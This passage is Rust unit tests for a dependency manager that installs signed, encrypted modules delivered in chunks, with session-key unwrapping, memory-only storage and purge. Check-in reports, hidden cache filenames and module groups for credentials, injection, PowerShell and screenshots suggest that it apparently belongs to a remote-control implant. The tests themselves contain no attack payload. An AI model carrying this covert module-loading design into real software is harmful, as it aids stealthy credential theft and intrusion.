        mgr.set_verify_key(sk.verifying_key());

        // Session wrap key.
        let session = [9u8; 32];
        mgr.set_session_key(&BASE64.encode(session)).unwrap();

        // Encrypt the payload into a dep blob.
        let master = [3u8; 32];
        let dep_key = derive_dep_key(&master, id, version).unwrap();
        let blob = mgr.config().cipher.encrypt(&dep_key, payload).unwrap();

        // Signed manifest matching the blob.
        let mut m = test_manifest(id, version, &sk);
        m.sha256 = sha256_hex(&blob);
        m.size = blob.len() as u64;
        sign_manifest(&sk, &mut m);
        let manifest_json = serde_json::to_string(&m).unwrap();
        mgr.handle_manifest(&BASE64.encode(manifest_json.as_bytes())).unwrap();

        // dep_key (wrapped master).
        let wrapped = wrap_master_key(&session, &master).unwrap();
        let key_msg = serde_json::json!({
            "id": id, "version": version, "wrapped_key": hex::encode(&wrapped)
        });
        // Chunks first, key second: also exercises the awaiting-key path
        // when the order is reversed (covered by a separate assertion).
        let total = (blob.len() + chunk_size - 1) / chunk_size;
        for (i, chunk) in blob.chunks(chunk_size).enumerate() {
            let digest = sha256_hex(chunk);
            let args = format!(
                "{}|{}|{}|{}|{}|{}",
                id, version, i, total, BASE64.encode(chunk), digest
            );
            let r = mgr.handle_chunk(&args).unwrap();
            if i + 1 < total {
                assert!(r.contains("[*]"), "intermediate reply: {}", r);
            }
        }
        let r = mgr.handle_dep_key(&BASE64.encode(key_msg.to_string().as_bytes()));
        assert!(r.is_ok(), "dep_key completion failed: {:?}", r);
    }

    // ── HKDF / cipher roundtrips ───────────────────────────────────────

    #[test]
    fn hkdf_matches_reference_vector() {
        // Reference vector computed independently (RFC 5869, salt = 32
        // zero bytes): master = bytes 0..32, info = b"rcm-dep" +
        // "errorsink" + "@" + "1.0.0", L = 32.
        let master: [u8; 32] = (0u8..32).collect::<Vec<u8>>().try_into().unwrap();
        let key = derive_dep_key(&master, "errorsink", "1.0.0").unwrap();
        assert_eq!(
            hex::encode(key),
            "f9cd1b8e0fa605a6aad802ed3ff1423bdfc58da10fcd45deffdb18e1013bb91b"
        );
    }

    #[test]
    fn hkdf_rejects_oversized_output() {
        assert!(hkdf_sha256(b"k", None, b"i", 255 * 32 + 1).is_err());
        assert!(hkdf_sha256(b"k", None, b"i", 64).unwrap().len() == 64);
    }

    #[test]
    fn aes256gcm_roundtrip() {
        let key = [1u8; 32];
        let pt = b"dep payload bytes";
        let ct = DepCipher::Aes256Gcm.encrypt(&key, pt).unwrap();
        assert_ne!(&ct[..], &pt[..]);
        assert_eq!(DepCipher::Aes256Gcm.decrypt(&key, &ct).unwrap(), pt);
        // Wrong key fails closed.
        assert!(DepCipher::Aes256Gcm.decrypt(&[2u8; 32], &ct).is_err());
        // Truncated input fails, never panics.
        assert!(DepCipher::Aes256Gcm.decrypt(&key, &ct[..8]).is_err());
    }

    #[test]
    fn xchacha20poly1305_roundtrip() {
        let key = [1u8; 32];
        let pt = b"dep payload bytes";
        let ct = DepCipher::XChaCha20Poly1305.encrypt(&key, pt).unwrap();
        assert_eq!(DepCipher::XChaCha20Poly1305.decrypt(&key, &ct).unwrap(), pt);
        assert!(DepCipher::XChaCha20Poly1305.decrypt(&[2u8; 32], &ct).is_err());
        assert!(DepCipher::XChaCha20Poly1305.decrypt(&key, &ct[..8]).is_err());
        // Cross-cipher use must fail (different nonce sizes/auth tags).
        assert!(DepCipher::Aes256Gcm.decrypt(&key, &ct).is_err());
    }

    #[test]
    fn session_wrap_roundtrip() {
        let session = [5u8; 32];
        let master = [6u8; 32];
        let wrapped = wrap_master_key(&session, &master).unwrap();
        assert_eq!(unwrap_master_key(&session, &wrapped).unwrap(), master);
        assert!(unwrap_master_key(&[7u8; 32], &wrapped).is_err());
    }

    // ── Manifest verification ──────────────────────────────────────────

    #[test]
    fn manifest_verify_positive() {
        let sk = test_signing_key();
        let m = test_manifest("errorsink", "1.0.0", &sk);
        m.verify_signature(&sk.verifying_key()).unwrap();
    }

    #[test]
    fn manifest_verify_negative_tamper_and_wrong_key() {
        let sk = test_signing_key();
        let mut m = test_manifest("errorsink", "1.0.0", &sk);
        // Tampered field breaks the signature.
        m.size = 4096;
        assert!(m.verify_signature(&sk.verifying_key()).is_err());
        // Wrong key rejects a correctly formed manifest.
        let other = SigningKey::from_bytes(&[8u8; 32]);
        let m2 = test_manifest("errorsink", "1.0.0", &sk);
        assert!(m2.verify_signature(&other.verifying_key()).is_err());
        // Garbage signature encoding rejected.
        let mut m3 = test_manifest("errorsink", "1.0.0", &sk);
        m3.signature = "zz".to_string();
        assert!(m3.verify_signature(&sk.verifying_key()).is_err());
    }

    #[test]
    fn manifest_canonical_form_is_sorted_and_compact() {
        let sk = test_signing_key();
        let m = test_manifest("errorsink", "1.0.0", &sk);
        let text = String::from_utf8(m.canonical_signed_bytes().unwrap()).unwrap();
        assert!(!text.contains(": "), "canonical JSON must be compact");
        assert!(!text.contains("signature"), "signature must not be signed");
        let cap = text.find("\"capabilities\"").unwrap();
        let id = text.find("\"id\"").unwrap();
        let sha = text.find("\"sha256\"").unwrap();
        assert!(cap < id && id < sha, "keys must serialize sorted: {}", text);
    }

    #[test]
    fn manifest_parse_gates() {
        let sk = test_signing_key();
        let good = serde_json::to_string(&test_manifest("errorsink", "1.0.0", &sk)).unwrap();
        assert!(DepManifest::parse(&good).is_ok());
        // Bad id, bad kind, oversize.
        let mut m = test_manifest("errorsink", "1.0.0", &sk);
        m.id = "Bad Id!".to_string();
        assert!(DepManifest::parse(&serde_json::to_string(&m).unwrap()).is_err());
        let mut m = test_manifest("errorsink", "1.0.0", &sk);
        m.kind = "exe".to_string();
        assert!(DepManifest::parse(&serde_json::to_string(&m).unwrap()).is_err());
        let mut m = test_manifest("errorsink", "1.0.0", &sk);
        m.size = MAX_DEP_BYTES + 1;
        assert!(DepManifest::parse(&serde_json::to_string(&m).unwrap()).is_err());
        // ABI gate: same major, <= ours passes; newer minor fails.
        assert!(test_manifest("errorsink", "1.0.0", &sk).abi_compatible());
        let mut m = test_manifest("errorsink", "1.0.0", &sk);
        m.min_agent_abi = "2.0.0".to_string();
        assert!(!m.abi_compatible());
        let mut m = test_manifest("errorsink", "1.0.0", &sk);
        m.min_agent_abi = "1.99.0".to_string();
        assert!(!m.abi_compatible());
    }

    // ── Store backends ─────────────────────────────────────────────────

    // DiskCache exists only in the default profile; dep_mem_only builds
    // compile it out, so its test is gated the same way.
    #[cfg(not(dep_mem_only))]
    #[test]
    fn disk_cache_store_list_read_remove_purge() {
        let dir = tempfile::tempdir().unwrap();
        let sk = test_signing_key();
        let m = test_manifest("errorsink", "1.0.0", &sk);
        let mut store = DiskCache::create(dir.path()).unwrap();
        store.store_blob(&m, b"ciphertext-bytes", "deadbeef", "aes256gcm").unwrap();

        let listed = store.list_cached();
        assert_eq!(listed.len(), 1);
        assert_eq!(listed[0].manifest.id, "errorsink");
        assert_eq!(listed[0].wrapped_key, "deadbeef");
        assert_eq!(store.read_blob("errorsink", "1.0.0").unwrap(), b"ciphertext-bytes");

        // Random hex file names: no dep id appears on disk.
        let names: Vec<String> = std::fs::read_dir(dir.path())
            .unwrap()
            .flatten()
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .collect();
        assert_eq!(names.len(), 2);
        assert!(names.iter().all(|n| !n.contains("errorsink")));

        assert_eq!(store.remove("errorsink"), 1);
        assert!(store.list_cached().is_empty());

        store.store_blob(&m, b"x", "aa", "aes256gcm").unwrap();
        store.purge();
        assert!(store.list_cached().is_empty());
        let remaining: Vec<_> = std::fs::read_dir(dir.path()).unwrap().flatten().collect();
        assert!(remaining.is_empty(), "purge left files behind");
    }

    #[test]
    fn memory_only_store_roundtrip_and_purge() {
        let sk = test_signing_key();
        let m = test_manifest("errorsink", "1.0.0", &sk);
        let mut store = MemoryOnly::new();
        store.store_blob(&m, b"ct", "aa", "aes256gcm").unwrap();
        assert_eq!(store.read_blob("errorsink", "1.0.0").unwrap(), b"ct");
        assert_eq!(store.list_cached().len(), 1);
        assert_eq!(store.remove("errorsink"), 1);
        assert!(store.read_blob("errorsink", "1.0.0").is_none());
    }

    // ── Fetch pipeline (mock transfer) ─────────────────────────────────

    /// Serializes tests that toggle the process-global error-sink flag
    /// (installing "errorsink" sets it; purge("all") resets it), so parallel
    /// test threads cannot interleave the assert with the reset.
    static SINK_TEST_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

    #[cfg(not(dep_mem_only))]
    #[test]
    fn fetch_pipeline_mock_transfer_disk_mode() {
        let _g = INSTALL_TEST_LOCK.lock().unwrap();
        let _sink_guard = SINK_TEST_LOCK.lock().unwrap();
        crate::logging::set_error_sink_active(false);
        let dir = tempfile::tempdir().unwrap();
        let mut mgr = DepManager::with_config(test_config(dir.path(), DepMode::Disk)).unwrap();
        install_via_mock_transfer(&mut mgr, "errorsink", "1.0.0", b"\"dep output\"", 7);
        assert!(mgr.is_installed("errorsink"));
        // errorsink shim activated the file error sink.
        assert!(crate::logging::error_sink_active());
        crate::logging::set_error_sink_active(false);
        // At-rest copy is ciphertext: the plaintext must not appear on disk.
        let mut disk_bytes = Vec::new();
        for e in std::fs::read_dir(dir.path()).unwrap().flatten() {
            if e.path().extension().and_then(|x| x.to_str()) == Some("dep") {
                disk_bytes = std::fs::read(e.path()).unwrap();
            }
        }
        assert!(!disk_bytes.is_empty());
        assert_ne!(disk_bytes, b"\"dep output\"");
        // Cached ref for the check-in report.
        assert_eq!(mgr.cached_refs()[0].id, "errorsink");
        // Purge clears everything.
        mgr.purge("errorsink").unwrap();
        assert!(!mgr.is_installed("errorsink"));
        assert!(mgr.cached_refs().is_empty());
    }

    #[test]
    fn fetch_pipeline_mock_transfer_memory_mode() {
        let _g = INSTALL_TEST_LOCK.lock().unwrap();
        let _sink_guard = SINK_TEST_LOCK.lock().unwrap();
        let dir = tempfile::tempdir().unwrap();
        let mut mgr = DepManager::with_config(test_config(dir.path(), DepMode::Memory)).unwrap();
        install_via_mock_transfer(&mut mgr, "memdep", "2.1.0", b"\"ok\"", 5);
        assert!(mgr.is_installed("memdep"));
        // Memory mode writes nothing to the cache dir.
        let entries: Vec<_> = std::fs::read_dir(dir.path()).unwrap().flatten().collect();
        assert!(entries.is_empty());
        mgr.purge("all").unwrap();
        assert!(!mgr.is_installed("memdep"));
    }

    #[test]
    fn pipeline_rejects_bad_chunk_sha_and_blob_tamper() {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let dir = tempfile::tempdir().unwrap();
        let mut mgr = DepManager::with_config(test_config(dir.path(), DepMode::Memory)).unwrap();
        let sk = test_signing_key();
        mgr.set_verify_key(sk.verifying_key());

        // Bad chunk digest refused before buffering.
        let r = mgr.handle_chunk("x|1.0.0|0|1|aGk=|0000");
        assert!(r.is_err());

        // Manifest announces sha256 that the blob will not match.
        let mut m = test_manifest("x", "1.0.0", &sk);
        m.sha256 = "f".repeat(64);
        m.size = 2;
        sign_manifest(&sk, &mut m);
        mgr.handle_manifest(&BASE64.encode(serde_json::to_string(&m).unwrap())).unwrap();
        let r = mgr.handle_chunk("x|1.0.0|0|1|aGk="); // "hi"
        assert!(r.is_err(), "tampered blob accepted");
    }

    #[test]
    fn dep_key_wrong_session_key_fails() {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let dir = tempfile::tempdir().unwrap();
        let mut mgr = DepManager::with_config(test_config(dir.path(), DepMode::Memory)).unwrap();
        mgr.set_session_key(&BASE64.encode([1u8; 32])).unwrap();
        let wrapped = wrap_master_key(&[2u8; 32], &[3u8; 32]).unwrap();
        let msg = serde_json::json!({"id":"x","version":"1.0.0","wrapped_key":hex::encode(wrapped)});
        assert!(mgr.handle_dep_key(&BASE64.encode(msg.to_string().as_bytes())).is_err());
        // No session key at all: also refused.
        let mut mgr2 = DepManager::with_config(test_config(dir.path(), DepMode::Memory)).unwrap();
        let msg2 = serde_json::json!({"id":"x","version":"1.0.0","wrapped_key":"00"});
        assert!(mgr2.handle_dep_key(&BASE64.encode(msg2.to_string().as_bytes())).is_err());
    }

    // ── Auto-fetch stub ────────────────────────────────────────────────

    #[test]
    fn auto_fetch_success_when_install_completes() {
        let dir = tempfile::tempdir().unwrap();
        let mut cfg = test_config(dir.path(), DepMode::Memory);
        cfg.fetch_timeout = std::time::Duration::from_secs(3);
        let mgr = Arc::new(Mutex::new(DepManager::with_config(cfg).unwrap()));

        let worker = mgr.clone();
        std::thread::spawn(move || {
            std::thread::sleep(std::time::Duration::from_millis(150));
            let sk = test_signing_key();
            let m = test_manifest("latedep", "1.0.0", &sk);
            let mut g = worker.lock().unwrap();
            g.installed.insert(
                "latedep".to_string(),
                InstalledDep { manifest: m, payload: Zeroizing::new(b"{}".to_vec()) },
            );
            g.signal_fetch("latedep");
        });

        let out = call_with_fetch_shared(&mgr, "latedep", "run", "{}");
        // rules-less rhai dep payload "{}" runs as an empty rhai program;
        // the point is: dispatch happened after the fetch completed.
        assert!(!out.starts_with("Error:"), "unexpected error: {}", out);
    }

    #[test]
    fn auto_fetch_timeout_returns_clear_error() {
        let dir = tempfile::tempdir().unwrap();
        let mut cfg = test_config(dir.path(), DepMode::Memory);
        cfg.fetch_timeout = std::time::Duration::from_secs(1);
        let mgr = Arc::new(Mutex::new(DepManager::with_config(cfg).unwrap()));
        let out = call_with_fetch_shared(&mgr, "ghostdep", "run", "{}");
        assert!(out.starts_with("Error:"), "expected error, got: {}", out);
        assert!(out.contains("timed out"), "expected timeout message: {}", out);
        // Disabled auto-fetch errors immediately.
        let mut cfg2 = test_config(dir.path(), DepMode::Memory);
        cfg2.auto_fetch = false;
        let mgr2 = Arc::new(Mutex::new(DepManager::with_config(cfg2).unwrap()));
        let out2 = call_with_fetch_shared(&mgr2, "ghostdep", "run", "{}");
        assert!(out2.contains("auto-fetch is disabled"), "got: {}", out2);
    }

    #[test]
    fn dispatch_unknown_fn_and_missing_dep_error() {
        let dir = tempfile::tempdir().unwrap();
        let mgr = DepManager::with_config(test_config(dir.path(), DepMode::Memory)).unwrap();
        assert!(mgr.dispatch("nope", "run", "").is_err());
    }

    #[test]
    fn checkin_report_shape() {
        let dir = tempfile::tempdir().unwrap();
        let mgr = DepManager::with_config(test_config(dir.path(), DepMode::Memory)).unwrap();
        let caps = mgr.capabilities();
        assert!(caps.contains(&"core".to_string()));
        assert_eq!(DepManifest::host_platform(),
            format!("{}-{}", std::env::consts::OS, std::env::consts::ARCH));
    }

    #[test]
    fn env_config_defaults_and_fail_fast() {
        // Defaults when vars are unset (test env must not set them).
        std::env::remove_var("RCM_DEP_CIPHER");
        std::env::remove_var("RCM_DEP_MODE");
        std::env::remove_var("RCM_DEP_CACHE_DIR");
        std::env::remove_var("RCM_DEP_AUTO_FETCH");
        std::env::remove_var("RCM_DEP_FETCH_TIMEOUT_SECS");
        let cfg = DepsConfig::from_env().unwrap();
        assert_eq!(cfg.cipher, DepCipher::Aes256Gcm);
        // Default profile: unset RCM_DEP_MODE means disk. dep_mem_only
        // profile: the disk cache is not compiled in, so the default is
        // memory.
        #[cfg(not(dep_mem_only))]
        assert_eq!(cfg.mode, DepMode::Disk);
        #[cfg(dep_mem_only)]
        assert_eq!(cfg.mode, DepMode::Memory);
        assert!(cfg.auto_fetch);
        assert_eq!(cfg.fetch_timeout, std::time::Duration::from_secs(120));

        std::env::set_var("RCM_DEP_CIPHER", "rot13");
        assert!(DepsConfig::from_env().is_err());
        std::env::set_var("RCM_DEP_CIPHER", "xchacha20poly1305");
        assert_eq!(DepsConfig::from_env().unwrap().cipher, DepCipher::XChaCha20Poly1305);
        std::env::remove_var("RCM_DEP_CIPHER");

        std::env::set_var("RCM_DEP_MODE", "memory");
        assert_eq!(DepsConfig::from_env().unwrap().mode, DepMode::Memory);
        std::env::set_var("RCM_DEP_MODE", "bogus");
        assert!(DepsConfig::from_env().is_err());
        std::env::remove_var("RCM_DEP_MODE");

        // dep_mem_only profile: an explicit disk request is rejected (the
        // build cannot honor it); the default profile accepts it.
        std::env::set_var("RCM_DEP_MODE", "disk");
        #[cfg(not(dep_mem_only))]
        assert_eq!(DepsConfig::from_env().unwrap().mode, DepMode::Disk);
        #[cfg(dep_mem_only)]
        assert!(DepsConfig::from_env().is_err());
        std::env::remove_var("RCM_DEP_MODE");

        std::env::set_var("RCM_DEP_AUTO_FETCH", "maybe");
        assert!(DepsConfig::from_env().is_err());
        std::env::set_var("RCM_DEP_AUTO_FETCH", "false");
        assert!(!DepsConfig::from_env().unwrap().auto_fetch);
        std::env::remove_var("RCM_DEP_AUTO_FETCH");

        std::env::set_var("RCM_DEP_FETCH_TIMEOUT_SECS", "0");
        assert!(DepsConfig::from_env().is_err());
        std::env::set_var("RCM_DEP_FETCH_TIMEOUT_SECS", "30");
        assert_eq!(DepsConfig::from_env().unwrap().fetch_timeout, std::time::Duration::from_secs(30));
        std::env::remove_var("RCM_DEP_FETCH_TIMEOUT_SECS");
    }

    // ── dep_mem_only profile ────────────────────────────────────────────
    // Compiled only under --cfg dep_mem_only (builder `--deps mem-only`).

    /// The store factory is compile-time forced to MemoryOnly: even a
    /// hand-built Disk-mode config cannot reach disk persistence in a
    /// dep_mem_only build.
    #[cfg(dep_mem_only)]
    #[test]
    fn dep_mem_only_factory_forces_memory_store() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = test_config(dir.path(), DepMode::Disk);
        let mut mgr = DepManager::with_config(cfg).unwrap();
        // The recorded mode is coerced too: status must not claim "disk".
        assert_eq!(mgr.config().mode, DepMode::Memory);
        let sk = test_signing_key();
        let m = test_manifest("errorsink", "1.0.0", &sk);
        mgr.store
            .store_blob(&m, b"ciphertext-bytes", "deadbeef", "aes256gcm")
            .unwrap();
        // MemoryOnly semantics: entries are listed, but nothing was
        // written to the cache dir.
        assert_eq!(mgr.store.list_cached().len(), 1);
        assert!(std::fs::read_dir(dir.path()).unwrap().next().is_none());
    }
    // ── Chunk staging: missing index / digest mismatch / short blob ────

    /// Stage session key + signed manifest + dep key for a dep blob; return
    /// the per-chunk wire args ("id|ver|idx|total|b64|sha256") in order.
    fn staged_chunk_args(
        mgr: &mut DepManager,
        id: &str,
        version: &str,
        payload: &[u8],
        chunk_size: usize,
        caps: &[&str],
    ) -> (Vec<u8>, Vec<String>) {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let sk = test_signing_key();
        mgr.set_verify_key(sk.verifying_key());
        mgr.set_session_key(&BASE64.encode([9u8; 32])).unwrap();
        let master = [3u8; 32];
        let dep_key = derive_dep_key(&master, id, version).unwrap();
        let blob = mgr.config().cipher.encrypt(&dep_key, payload).unwrap();
        let mut m = test_manifest(id, version, &sk);
        m.capabilities = caps.iter().map(|c| c.to_string()).collect();
        m.sha256 = sha256_hex(&blob);
        m.size = blob.len() as u64;
        sign_manifest(&sk, &mut m);
        let manifest_json = serde_json::to_string(&m).unwrap();
        mgr.handle_manifest(&BASE64.encode(manifest_json.as_bytes())).unwrap();
        let wrapped = wrap_master_key(&[9u8; 32], &master).unwrap();
        let key_msg = serde_json::json!({
            "id": id, "version": version, "wrapped_key": hex::encode(&wrapped)
        });
        mgr.handle_dep_key(&BASE64.encode(key_msg.to_string().as_bytes())).unwrap();
        let total = (blob.len() + chunk_size - 1) / chunk_size;
        let args = blob
            .chunks(chunk_size)
            .enumerate()
            .map(|(i, c)| {
                format!(
                    "{}|{}|{}|{}|{}|{}",
                    id,
                    version,
                    i,
                    total,
                    BASE64.encode(c),
                    sha256_hex(c)
                )
            })
            .collect::<Vec<_>>();
        (blob, args)
    }

    #[test]
    fn chunk_stream_missing_index_stalls_then_completes() {
        let _g = INSTALL_TEST_LOCK.lock().unwrap();
        let dir = std::env::temp_dir().join(format!("rcm-dep-miss-{}", std::process::id()));
        let mut mgr = DepManager::with_config(test_config(&dir, DepMode::Memory)).unwrap();
        let id = "chunkdep";
        let version = "1.0.0";
        let (_blob, args) =
            staged_chunk_args(&mut mgr, id, version, b"chunk pipeline payload bytes", 8, &["test"]);
        assert!(args.len() >= 3, "need several chunks for this test");
        let missing = 2usize;
        // Deliver every chunk except `missing`: install must NOT complete,
        // and no panic/diagnostic must surface - the assembly just waits.
        for (i, a) in args.iter().enumerate() {
            if i == missing {
                continue;
            }
            let r = mgr.handle_chunk(a).unwrap();
            assert!(r.contains("[*]"), "reply {}: {}", i, r);
            assert!(!mgr.is_installed(id), "installed too early at chunk {}", i);
        }
        // Duplicate delivery of an already-seen chunk is harmless.
        let dup = mgr.handle_chunk(&args[0]).unwrap();
        assert!(dup.contains("[*]"), "duplicate chunk reply: {}", dup);
        assert!(!mgr.is_installed(id));
        // Delivering the missing index completes reassembly and installs.
        let r = mgr.handle_chunk(&args[missing]).unwrap();
        assert!(r.contains("dep installed:"), "final reply: {}", r);
        assert!(mgr.is_installed(id));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn chunk_stream_per_chunk_sha_mismatch_rejected() {
        let _g = INSTALL_TEST_LOCK.lock().unwrap();
        let dir = std::env::temp_dir().join(format!("rcm-dep-sha-{}", std::process::id()));
        let mut mgr = DepManager::with_config(test_config(&dir, DepMode::Memory)).unwrap();
        let id = "shadep";
        let version = "1.0.0";
        let (_blob, args) =
            staged_chunk_args(&mut mgr, id, version, b"per chunk digest check", 64, &["test"]);
        // Corrupt the declared digest of the first chunk: rejected at once.
        let mut owned: Vec<String> = args[0].split('|').map(|s| s.to_string()).collect();
        *owned.last_mut().unwrap() = "0".repeat(64);
        let bad = owned.join("|");
        let err = mgr.handle_chunk(&bad).unwrap_err();
        assert!(err.contains("sha256 mismatch"), "err: {}", err);
        assert!(!mgr.is_installed(id));
        // A wrong-chunk-digest delivery does not poison the assembly: the
        // valid stream still installs cleanly afterwards.
        for (i, a) in args.iter().enumerate() {
            let r = mgr.handle_chunk(a).unwrap();
            if i + 1 == args.len() {
                assert!(r.contains("dep installed:"), "final reply: {}", r);
            }
        }
        assert!(mgr.is_installed(id));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn chunk_stream_whole_blob_sha_mismatch_drops_without_install() {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let dir = std::env::temp_dir().join(format!("rcm-dep-badsha-{}", std::process::id()));
        let mut mgr = DepManager::with_config(test_config(&dir, DepMode::Memory)).unwrap();
        let sk = test_signing_key();
        mgr.set_verify_key(sk.verifying_key());
        mgr.set_session_key(&BASE64.encode([9u8; 32])).unwrap();
        let id = "badblob";
        let version = "1.0.0";
        let master = [3u8; 32];
        let dep_key = derive_dep_key(&master, id, version).unwrap();
        let blob = mgr.config().cipher.encrypt(&dep_key, b"payload").unwrap();
        // Manifest sha over DIFFERENT data: reassembly completes, then the
        // whole-blob verify must reject (silently dropped, no install).
        let mut m = test_manifest(id, version, &sk);
        m.sha256 = sha256_hex(b"different data");
        m.size = blob.len() as u64;
        sign_manifest(&sk, &mut m);
        let manifest_json = serde_json::to_string(&m).unwrap();
        mgr.handle_manifest(&BASE64.encode(manifest_json.as_bytes())).unwrap();
        let wrapped = wrap_master_key(&[9u8; 32], &master).unwrap();
        let key_msg = serde_json::json!({
            "id": id, "version": version, "wrapped_key": hex::encode(&wrapped)
        });
        mgr.handle_dep_key(&BASE64.encode(key_msg.to_string().as_bytes())).unwrap();
        let chunk_args = format!(
            "{}|{}|0|1|{}|{}",
            id,
            version,
            BASE64.encode(&blob),
            sha256_hex(&blob)
        );
        let err = mgr.handle_chunk(&chunk_args).unwrap_err();
        assert!(err.contains("sha256 mismatch"), "err: {}", err);
        assert!(!mgr.is_installed(id));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn chunk_stream_short_blob_size_mismatch() {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let dir = std::env::temp_dir().join(format!("rcm-dep-short-{}", std::process::id()));
        let mut mgr = DepManager::with_config(test_config(&dir, DepMode::Memory)).unwrap();
        let sk = test_signing_key();
        mgr.set_verify_key(sk.verifying_key());
        mgr.set_session_key(&BASE64.encode([9u8; 32])).unwrap();
        let id = "shortdep";
        let version = "1.0.0";
        let master = [3u8; 32];
        let dep_key = derive_dep_key(&master, id, version).unwrap();
        let blob = mgr.config().cipher.encrypt(&dep_key, b"payload").unwrap();
        // Manifest claims a LONGER blob than arrives: size gate fires.
        let mut m = test_manifest(id, version, &sk);
        m.sha256 = sha256_hex(&blob);
        m.size = (blob.len() + 16) as u64;
        sign_manifest(&sk, &mut m);
        let manifest_json = serde_json::to_string(&m).unwrap();
        mgr.handle_manifest(&BASE64.encode(manifest_json.as_bytes())).unwrap();
        let wrapped = wrap_master_key(&[9u8; 32], &master).unwrap();
        let key_msg = serde_json::json!({
            "id": id, "version": version, "wrapped_key": hex::encode(&wrapped)
        });
        mgr.handle_dep_key(&BASE64.encode(key_msg.to_string().as_bytes())).unwrap();
        let chunk_args = format!(
            "{}|{}|0|1|{}|{}",
            id,
            version,
            BASE64.encode(&blob),
            sha256_hex(&blob)
        );
        let err = mgr.handle_chunk(&chunk_args).unwrap_err();
        assert!(err.contains("size mismatch"), "err: {}", err);
        assert!(!mgr.is_installed(id));
        let _ = std::fs::remove_dir_all(&dir);
    }

    // ── Capability activation surface ────────────

    #[test]
    fn install_publishes_surface_and_purge_retracts_it() {
        let _g = INSTALL_TEST_LOCK.lock().unwrap();
        let dir = std::env::temp_dir().join(format!("rcm-dep-surf-{}", std::process::id()));
        let mut mgr = DepManager::with_config(test_config(&dir, DepMode::Memory)).unwrap();
        let id = "mediapack";
        let version = "1.0.0";
        // rhai-kind payload returning a marker string.
        let payload = b"let out = \"dep-payload-ok\"; out";
        // One single chunk (chunk size larger than the encrypted blob).
        let (_blob, args) = staged_chunk_args(
            &mut mgr,
            id,
            version,
            payload,
            64 * 1024,
            &["media", "clipboard"],
        );
        let r = mgr.handle_chunk(&args[0]).unwrap();
        assert!(r.contains("dep installed:"), "reply: {}", r);
        assert!(mgr.is_installed(id));
        // Surface: mediapack's groups published, its layer visible.
        let snap = crate::agent::scripting::depstub::surface_snapshot();
        assert!(
            snap.mask & crate::agent::scripting::depstub::GROUP_MEDIA != 0,
            "media group not activated: mask={:#x}",
            snap.mask
        );
        assert!(snap.layers.contains(id), "layer missing: {:?}", snap.layers);
        // A fresh engine self-syncs to the published rev (layer +
        // activation pulled without any manager involvement).
        let mut em = crate::agent::scripting::ExtensionManager::new();
        em.sync_dep_surface();
        assert_eq!(em.dep_rev, snap.rev, "engine rev did not track the surface");
        // Purge retracts the surface (engines re-register stubs on sync).
        mgr.purge("all").unwrap();
        let snap2 = crate::agent::scripting::depstub::surface_snapshot();
        assert_eq!(snap2.mask, 0, "mask after purge: {:#x}", snap2.mask);
        assert!(snap2.layers.is_empty(), "layers after purge: {:?}", snap2.layers);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn group_mask_maps_pack_ids_and_capabilities() {
        use crate::agent::scripting::depstub::*;
        assert!(group_mask_for_dep("mediapack", &[]) & GROUP_MEDIA != 0);
        assert!(group_mask_for_dep("credpack", &[]) & GROUP_CRED != 0);
        assert!(group_mask_for_dep("injectionpack", &[]) & GROUP_INJECTION != 0);
        assert!(group_mask_for_dep("psrunner", &[]) & GROUP_PS != 0);
        // Capability-driven mapping for third-party deps.
        let caps = vec!["screenshot".to_string()];
        assert!(group_mask_for_dep("customdep", &caps) & GROUP_MEDIA != 0);
        let caps = vec!["creds".to_string()];
        assert!(group_mask_for_dep("customdep", &caps) & GROUP_CRED != 0);
        let caps: Vec<String> = vec!["unrelated".to_string()];
        assert_eq!(group_mask_for_dep("customdep", &caps), 0);
    }

    // Serializes tests that COMPLETE a dep install: complete_install_with
    // publishes the process-global dep surface, so install-completing
    // tests must not race each other's surface assertions.
    static INSTALL_TEST_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

    /// Regression test for the dep-chunk-stage deadlock: an ext job thread
    /// holds the extension engine lock across its auto-fetch wait while the
    /// dep_chunk command completes the install on another thread. The
    /// install path must never take the engine lock - before the fix the
    /// chunk handler blocked on it inside complete_install_with and the
    /// two threads wedged each other (no installed event, no job output,
    /// manager lock stuck for every later dep command).
    #[test]
    fn install_never_blocks_on_the_engine_lock() {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let _g = INSTALL_TEST_LOCK.lock().unwrap();
        let mgr_arc = global_arc().clone();
        let old_timeout = {
            let mut m = mgr_arc.lock().unwrap();
            let _ = m.purge("all");
            let old = m.cfg.fetch_timeout;
            m.cfg.fetch_timeout = std::time::Duration::from_secs(8);
            old
        };
        let id = "deadlockdep";
        let version = "9.9.9";
        // Build session/manifest/key/chunk payloads on the global manager.
        let sk = test_signing_key();
        let session = [9u8; 32];
        let master = [3u8; 32];
        let (manifest_json, chunk_args, key_msg) = {
            let mut m = mgr_arc.lock().unwrap();
            m.set_verify_key(sk.verifying_key());
            let dep_key = derive_dep_key(&master, id, version).unwrap();
            let blob = DepCipher::Aes256Gcm
                .encrypt(&dep_key, b"let out = \"deadlock-ok\"; out")
                .unwrap();
            let mut man = test_manifest(id, version, &sk);
            man.sha256 = sha256_hex(&blob);
            man.size = blob.len() as u64;
            sign_manifest(&sk, &mut man);
            let wrapped = wrap_master_key(&session, &master).unwrap();
            (
                serde_json::to_string(&man).unwrap(),
                format!(
                    "{}|{}|0|1|{}|{}",
                    id,
                    version,
                    BASE64.encode(&blob),
                    sha256_hex(&blob)
                ),
                serde_json::json!({
                    "id": id, "version": version, "wrapped_key": hex::encode(&wrapped)
                })
                .to_string(),
            )
        };
        // Thread A: hold the engine lock across the whole auto-fetch wait,
        // exactly like handle_extension_bg does for ext:load jobs.
        let ext = Arc::new(std::sync::Mutex::new(
            crate::agent::scripting::ExtensionManager::new(),
        ));
        let ext_a = ext.clone();
        let mgr_a = mgr_arc.clone();
